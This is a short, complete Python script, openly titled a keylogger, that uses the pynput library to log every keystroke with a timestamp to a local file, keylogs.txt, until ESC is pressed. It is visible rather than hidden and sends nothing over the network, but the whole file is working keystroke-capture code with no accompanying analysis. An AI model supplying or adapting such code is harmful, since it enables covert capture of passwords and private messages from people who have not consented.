from pynput import keyboard
from datetime import datetime

print("Keylogger Started")
print("Press ESC to stop\n")

def on_press(key):
    with open("keylogs.txt", "a") as file:
        try:
            file.write(f"{datetime.now()} : {key.char}\n")
        except:
            file.write(f"{datetime.now()} : {key}\n")

def on_release(key):
    if key == keyboard.Key.esc:
        print("Keylogger Stopped")
        return False

with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
